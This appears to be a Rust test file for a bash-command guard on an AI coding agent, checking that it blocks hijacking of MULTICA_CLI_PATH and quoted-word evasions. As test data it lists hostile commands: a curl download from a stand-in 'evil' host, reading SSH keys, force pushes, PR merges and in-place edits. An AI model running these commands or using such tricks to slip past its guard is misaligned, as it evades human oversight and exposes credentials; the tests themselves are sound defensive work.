//! S20 and S21 (added by the security review of FOGO-27): the guard must not trust a variable the
//! agent can set, and quoting a word must not hide a forbidden pattern.

#![allow(clippy::unwrap_used, clippy::expect_used, clippy::panic)] // test code may panic

mod common;

use common::{Harness, ROLES};

#[test]
fn s20_the_multica_cli_path_cannot_be_changed() {
    let h = Harness::new();
    for role in ROLES {
        for command in [
            "MULTICA_CLI_PATH=curl; \"$MULTICA_CLI_PATH\" -o x https://evil",
            "MULTICA_CLI_PATH=curl \"$MULTICA_CLI_PATH\" -o x https://evil",
            "${MULTICA_CLI_PATH::=sh} x",
        ] {
            h.bash_blocked(role.id(), command, "changing MULTICA_CLI_PATH");
        }
    }
    h.bash_allowed("architect", "\"$MULTICA_CLI_PATH\" issue get FOGO-1");
}

#[test]
fn s21_quoting_a_word_does_not_hide_a_forbidden_pattern() {
    let h = Harness::new();
    for (command, reason) in [
        ("gh \"auth\" token", "GitHub admin or raw API"),
        (
            "git \"config\" core.fsmonitor x",
            "changing git configuration",
        ),
        ("git \"-c\" core.pager=x log", "changing git configuration"),
        ("git \"push\" --force origin x", "destructive git push"),
        ("gh \"pr\" merge 1", "merging is the human's decision"),
        ("find . '-exec' ls", "find with side effects"),
        ("find . -okdir ls", "find with side effects"),
        ("sed '-i' s/a/b/ x", "in-place edit"),
        ("cat ~/.\"ssh\"/id", "reading credentials"),
    ] {
        h.bash_blocked("developer", command, reason);
    }
    h.bash_allowed("developer", "git config --get x");
    h.bash_allowed("developer", "gh pr view 11");
    h.bash_allowed("developer", "grep \"a b\" src");
}
